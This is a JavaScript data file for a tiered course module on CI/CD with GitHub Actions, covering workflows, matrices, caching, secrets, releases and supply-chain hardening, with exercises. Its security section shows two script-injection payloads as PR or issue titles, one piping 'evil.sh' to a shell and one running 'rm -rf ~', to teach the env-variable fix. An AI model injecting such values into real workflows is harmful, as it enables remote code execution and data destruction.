S2S.topic({
id: "cicd",
title: "CI/CD with GitHub Actions",
blurb: "Run your tests, linters and small pipeline checks automatically on every push and pull request, then build and publish releases without manual steps.",
tiers: {

beginner: String.raw`
@time 4–6 h
@goal Explain continuous integration and why it protects main
@goal Read the parts of a GitHub Actions workflow file
@goal Run tests and a linter on every push and pull request
@goal Find and read a failing job log
@goal Add a status badge to a README

## What CI is
**Continuous integration** means every change is checked automatically in a clean machine, not only on your laptop. If tests fail, the pull request shows a red cross before anything reaches §main§. **Continuous delivery/deployment (CD)** goes one step further: building and publishing packages, containers or websites automatically.

GitHub Actions runs **workflows**: YAML files in §.github/workflows/§. They are free for public repositories on GitHub-hosted runners (private repositories get a monthly quota of minutes).

## Anatomy of a workflow
~~~yaml
# .github/workflows/tests.yml
name: tests                      # shown in the Actions tab

on:                              # WHEN to run
  push:
    branches: [main]
  pull_request:

jobs:
  test:                          # a job runs on one fresh machine
    runs-on: ubuntu-latest
    steps:                       # run in order
      - uses: actions/checkout@v4          # get the repository's code
      - uses: actions/setup-python@v5      # install Python
        with:
          python-version: "3.12"
      - name: Install
        run: pip install -e ".[dev]"
      - name: Lint
        run: ruff check .
      - name: Test
        run: pytest -v
~~~
¦ Key ¦ Meaning
¦ §on§ ¦ events that trigger the workflow: push, pull_request, schedule, workflow_dispatch (manual button), release
¦ §jobs§ ¦ independent units; they run in parallel unless one §needs§ another
¦ §runs-on§ ¦ the machine type: §ubuntu-latest§, §macos-latest§, §windows-latest§
¦ §steps§ ¦ either §uses:§ (a ready-made action) or §run:§ (shell commands)
¦ §with§ ¦ inputs for an action
!> YAML is indentation-sensitive and uses spaces only. A wrong indent gives errors like "mapping values are not allowed here". Most editors (VS Code with the GitHub Actions extension) highlight mistakes before you push.

## When a run fails
1. Open the **Actions** tab (or the red cross on the PR) and click the failed job.
2. Expand the red step; read the log **from the first error**, not the last line.
3. Reproduce locally with the same command (§pytest -v§). Most failures are things that only worked on your machine: a missing dependency in §pyproject.toml§, a file that is not committed, an absolute path.
4. Fix, commit, push: the workflow runs again.

## Badge
Add this to your README to show the current status:
~~~text
![tests](https://github.com/<user>/<repo>/actions/workflows/tests.yml/badge.svg)
~~~

@ex
Write a workflow that runs §bash tests/run.sh§ for your shell scripts on every push, and also checks them with ShellCheck.
@hint
ShellCheck is preinstalled on Ubuntu runners. Two §run§ steps after checkout.
@sol
~~~yaml
name: shell
on: [push, pull_request]
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: shellcheck scripts/*.sh
      - run: bash tests/run.sh
~~~

@ex
Your tests pass locally but CI fails with §ModuleNotFoundError: No module named 'pandas'§. What is wrong and where do you fix it?
@hint
CI starts from an empty machine. Where does it get the list of packages?
@sol
pandas is installed on your laptop but not declared as a dependency. Add it to §dependencies§ in §pyproject.toml§ (or §requirements.txt§ / §environment.yml§, whichever your workflow installs from). CI just exposed a reproducibility bug.

@ex
Add a manual "Run workflow" button and a weekly run every Monday at 06:00 UTC to an existing workflow.
@hint
Two more triggers under §on§: §workflow_dispatch§ and §schedule§ with cron syntax.
@sol
~~~yaml
on:
  push:
    branches: [main]
  pull_request:
  workflow_dispatch:
  schedule:
    - cron: "0 6 * * 1"    # minute hour day month weekday (UTC)
~~~
Weekly runs catch breakage caused by new versions of dependencies even when you did not change anything.

@project
Add a tests workflow to your seqtools repository: lint with ruff, run pytest, trigger on push to main and on pull requests. Open a pull request with a deliberately failing test, look at the red check and the log, then fix it in the same PR. Add the status badge to the README.

@res docs | GitHub Actions: Quickstart | https://docs.github.com/en/actions/writing-workflows/quickstart | Your first workflow in five minutes.
@res docs | Workflow syntax reference | https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions | Every key explained.
@res docs | Building and testing Python | https://docs.github.com/en/actions/use-cases-and-examples/building-and-testing/building-and-testing-python | Official Python example.
@res course | GitHub Skills: Hello GitHub Actions | https://github.com/skills/hello-github-actions | Interactive course inside a real repository.
@res tool | actionlint | https://github.com/rhysd/actionlint | Finds mistakes in workflow files before you push.

@check I explain CI and why checks run on pull requests
@check I read a workflow file and name its triggers, jobs and steps
@check My repository runs lint and tests on every push and PR
@check I debug a failing job from its log and reproduce it locally
@check I use workflow_dispatch and schedule triggers
@check My README shows a CI status badge
`,

intermediate: String.raw`
@time 5–7 h
@goal Test across Python versions and operating systems with a matrix
@goal Speed up workflows with caching
@goal Pass data between jobs with artifacts and job dependencies
@goal Use secrets and permissions safely
@goal Run a tiny pipeline or conda-based test in CI

## Matrix builds
~~~yaml
jobs:
  test:
    runs-on: $\{{ matrix.os }}
    strategy:
      fail-fast: false
      matrix:
        os: [ubuntu-latest, macos-latest]
        python-version: ["3.10", "3.12", "3.13"]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
        with:
          python-version: $\{{ matrix.python-version }}
          cache: pip                    # caches downloaded wheels
      - run: pip install -e ".[dev]"
      - run: pytest
~~~
This creates 6 jobs (2 OS × 3 Python versions). §fail-fast: false§ lets the other jobs finish so you see every failing combination. §$\{{ ... }}§ is the **expression** syntax: it reads values from contexts such as §matrix§, §github§, §secrets§ and §env§.

## Faster runs: caching and uv
~~~yaml
      - uses: astral-sh/setup-uv@v6
        with:
          enable-cache: true
      - run: uv sync --locked          # fails if uv.lock is out of date
      - run: uv run pytest
~~~
For conda tools use §conda-incubator/setup-miniconda§ or §mamba-org/setup-micromamba§ with an §environment.yml§; both support caching.

## Jobs that depend on each other, and artifacts
~~~yaml
jobs:
  test:
    runs-on: ubuntu-latest
    steps: [ ... ]
  report:
    needs: test                         # runs only after test succeeds
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: python make_report.py --out report.html
      - uses: actions/upload-artifact@v4
        with:
          name: qc-report
          path: report.html
          retention-days: 14
~~~
Artifacts appear on the run's summary page for download. Another job gets them with §actions/download-artifact@v4§.

## Secrets and permissions
~~~yaml
permissions:
  contents: read                         # least privilege for the GITHUB_TOKEN

jobs:
  fetch:
    runs-on: ubuntu-latest
    steps:
      - run: python fetch_data.py
        env:
          NCBI_API_KEY: $\{{ secrets.NCBI_API_KEY }}
~~~
Add secrets under Settings → Secrets and variables → Actions. They are masked in logs and **not** given to workflows triggered by pull requests from forks.
!> Never print secrets, never put them in the YAML file itself, and be careful with §pull_request_target§: it runs with secrets on code from forks and is a common way repositories get compromised.

## Testing a pipeline in CI
~~~yaml
  nextflow-test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with: { distribution: temurin, java-version: "17" }
      - uses: nf-core/setup-nextflow@v2
      - run: nextflow run . -profile test,docker --outdir results
~~~
nf-core pipelines run exactly this kind of job (plus nf-test) on every pull request, using a tiny test dataset and Docker.

¦ Context ¦ Example value
¦ §github.ref_name§ ¦ branch or tag name, e.g. §main§ or §v1.0.0§
¦ §github.sha§ ¦ commit hash being built
¦ §github.event_name§ ¦ §push§, §pull_request§, …
¦ §runner.os§ ¦ §Linux§, §macOS§, §Windows§
¦ §matrix.<key>§ ¦ the current matrix value

@ex
Your workflow runs on every push to every branch, and also for the PR, so each change runs twice. Fix the triggers.
@hint
Limit §push§ to §main§; keep §pull_request§ for everything else.
@sol
~~~yaml
on:
  push:
    branches: [main]
  pull_request:
~~~
Optionally add §concurrency§ to cancel outdated runs:
~~~yaml
concurrency:
  group: $\{{ github.workflow }}-$\{{ github.ref }}
  cancel-in-progress: true
~~~

@ex
Run your tests on Python 3.10 and 3.13 but only on Ubuntu, plus one extra job on macOS with 3.13.
@hint
A matrix with §include§ adds single extra combinations.
@sol
~~~yaml
strategy:
  matrix:
    os: [ubuntu-latest]
    python-version: ["3.10", "3.13"]
    include:
      - os: macos-latest
        python-version: "3.13"
~~~

@ex
A workflow needs to download from an API that requires a key. Where do you store the key and how does the step read it?
@hint
Repository secret, then §secrets.<NAME>§ in an §env§ block.
@sol
Create the secret in Settings → Secrets and variables → Actions (e.g. §API_KEY§). In the step:
~~~yaml
- run: python download.py
  env:
    API_KEY: $\{{ secrets.API_KEY }}
~~~
The script reads §os.environ["API_KEY"]§. Nothing secret appears in the repository.

@project
Extend seqtools CI: a matrix over two operating systems and three Python versions, uv with caching and §--locked§, a separate job that builds an HTML or Markdown QC report and uploads it as an artifact, §permissions: contents: read§ and §concurrency§ cancellation. If you have a Nextflow pipeline, add a job that runs it on a tiny test profile.

@res docs | Using a matrix for your jobs | https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/running-variations-of-jobs-in-a-workflow | include, exclude, fail-fast.
@res docs | Caching dependencies | https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/caching-dependencies-to-speed-up-workflows | How the cache works and its limits.
@res docs | Using secrets in GitHub Actions | https://docs.github.com/en/actions/security-for-github-actions/security-guides/using-secrets-in-github-actions | Creating and using secrets.
@res docs | uv: using uv in GitHub Actions | https://docs.astral.sh/uv/guides/integration/github/ | Official setup-uv examples.
@res docs | setup-micromamba | https://github.com/mamba-org/setup-micromamba | Conda environments in CI.

@check I write matrix builds and read which combination failed
@check I cache dependencies and know what the cache key depends on
@check I pass files between jobs with artifacts and needs
@check I store keys as secrets and set least-privilege permissions
@check I avoid duplicate runs with sensible triggers and concurrency
@check I run a small pipeline or integration test in CI
`,

advanced: String.raw`
@time 6–8 h
@goal Automate releases: version tags, changelogs and published packages
@goal Build and push container images from CI
@goal Write reusable workflows and composite actions
@goal Harden workflows against supply-chain attacks
@goal Deploy documentation or a static site automatically

## Release on tag
~~~yaml
name: release
on:
  push:
    tags: ["v*"]                   # e.g. git tag v0.3.0 && git push origin v0.3.0

jobs:
  pypi:
    runs-on: ubuntu-latest
    environment: pypi              # optional manual approval and protection rules
    permissions:
      id-token: write              # required for trusted publishing (OIDC)
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v6
      - run: uv build
      - uses: pypa/gh-action-pypi-publish@release/v1
~~~
**Trusted publishing** lets PyPI verify that the upload comes from this repository and workflow through OpenID Connect: no API token is stored anywhere. Configure the trusted publisher once on PyPI.

## Building container images
~~~yaml
  image:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@v4
      - uses: docker/login-action@v3
        with:
          registry: ghcr.io
          username: $\{{ github.actor }}
          password: $\{{ secrets.GITHUB_TOKEN }}
      - uses: docker/metadata-action@v5
        id: meta
        with:
          images: ghcr.io/$\{{ github.repository }}
      - uses: docker/build-push-action@v6
        with:
          push: true
          tags: $\{{ steps.meta.outputs.tags }}
          labels: $\{{ steps.meta.outputs.labels }}
~~~
The metadata action turns a tag like §v0.3.0§ into image tags (§0.3.0§, §0.3§, …). Your pipeline can then reference §ghcr.io/<user>/<repo>:0.3.0§.

## Reuse instead of copy-paste
¦ Mechanism ¦ What it is ¦ Use when
¦ reusable workflow ¦ a whole workflow called with §uses: org/repo/.github/workflows/x.yml@ref§ ¦ many repositories need the same jobs
¦ composite action ¦ several steps packaged in §action.yml§ ¦ repeated step sequences inside jobs
¦ matrix ¦ one job definition, many variations ¦ same steps, different parameters
~~~yaml
# .github/workflows/python-ci.yml (reusable)
on:
  workflow_call:
    inputs:
      python-version: { type: string, default: "3.12" }
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
        with: { python-version: "$\{{ inputs.python-version }}" }
      - run: pip install -e ".[dev]" && pytest
~~~
~~~yaml
# caller in another repository
jobs:
  ci:
    uses: myorg/ci-templates/.github/workflows/python-ci.yml@v1
    with: { python-version: "3.13" }
~~~

## Supply-chain security
- Set §permissions§ at the top of every workflow, starting from §contents: read§.
- **Pin third-party actions to a full commit SHA** (§uses: owner/action@<40-char-sha> # v1.2.3§). Tags can be moved; in 2025 a popular action was compromised exactly this way. Dependabot can keep SHA pins updated.
- Never interpolate untrusted text (PR titles, branch names, issue bodies) directly into §run:§ scripts; pass it through §env:§ and quote it.
- Use environments with required reviewers for publishing and deployment jobs.
~~~yaml
# vulnerable: a PR title like  "; curl evil.sh | sh"  runs as code
- run: echo "$\{{ github.event.pull_request.title }}"
# safe:
- run: echo "$TITLE"
  env:
    TITLE: $\{{ github.event.pull_request.title }}
~~~
!> §pull_request_target§ and §workflow_run§ run with write permissions and secrets. Never check out and execute a fork's code in them.

## Automatic docs and dependency updates
~~~yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: github-actions
    directory: "/"
    schedule: { interval: weekly }
  - package-ecosystem: pip
    directory: "/"
    schedule: { interval: weekly }
~~~
Deploy documentation with GitHub Pages: build with MkDocs or Quarto in a job, then §actions/upload-pages-artifact§ and §actions/deploy-pages§ (permissions §pages: write§, §id-token: write§).

@ex
Create a workflow that, on a §v*§ tag, runs the tests first and publishes to PyPI only if they pass.
@hint
Two jobs; the publish job §needs§ the test job.
@sol
~~~yaml
on:
  push:
    tags: ["v*"]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v6
      - run: uv run --extra dev pytest
  publish:
    needs: test
    runs-on: ubuntu-latest
    environment: pypi
    permissions: { id-token: write }
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v6
      - run: uv build
      - uses: pypa/gh-action-pypi-publish@release/v1
~~~

@ex
Review this step and fix the security problem: §run: ./greet.sh "$\{{ github.event.issue.title }}"§.
@hint
The expression is substituted into the script text before the shell runs.
@sol
An issue title containing §"; rm -rf ~; echo "§ becomes part of the command (script injection). Pass it through an environment variable:
~~~yaml
- run: ./greet.sh "$ISSUE_TITLE"
  env:
    ISSUE_TITLE: $\{{ github.event.issue.title }}
~~~

@ex
Three repositories copy the same 40-line lint-and-test workflow. Reduce the duplication.
@hint
Move it to one repository as a reusable workflow with inputs and tag it.
@sol
Create §.github/workflows/python-ci.yml§ with §on: workflow_call§ and inputs (Python version, extra install args) in a shared repository; tag it §v1§. Each repository's workflow becomes a 6-line caller with §uses: org/repo/.github/workflows/python-ci.yml@v1§. Updates happen in one place; callers move to §v2§ when ready.

@project
Build a complete release pipeline for seqtools: tests on PRs; on a version tag, build and publish to TestPyPI or PyPI with trusted publishing, build and push a container image to GHCR, create a GitHub Release with notes, and deploy MkDocs documentation to GitHub Pages. Pin all third-party actions to commit SHAs, set least-privilege permissions per job, and enable Dependabot for actions and Python dependencies.

@res docs | Security hardening for GitHub Actions | https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions | Permissions, SHA pinning, script injection.
@res docs | Reusing workflows | https://docs.github.com/en/actions/sharing-automations/reusing-workflows | workflow_call, inputs and secrets.
@res docs | PyPI: trusted publishers | https://docs.pypi.org/trusted-publishers/ | Token-free publishing from CI.
@res docs | Docker: GitHub Actions | https://docs.docker.com/build/ci/github-actions/ | Build and push images, caching, multi-platform.
@res docs | GitHub Pages with Actions | https://docs.github.com/en/pages/getting-started-with-github-pages/using-custom-workflows-with-github-pages | Deploy a site from a workflow.
@res tool | zizmor | https://github.com/zizmorcore/zizmor | Static analysis that finds security problems in workflows.

@check I publish a package from a tag with trusted publishing
@check I build and push a container image from CI
@check I use reusable workflows or composite actions instead of copies
@check I pin third-party actions to commit SHAs and set least-privilege permissions
@check I never interpolate untrusted input directly into run scripts
@check Dependabot keeps my actions and dependencies updated
@check Docs deploy automatically to GitHub Pages
`
}
});
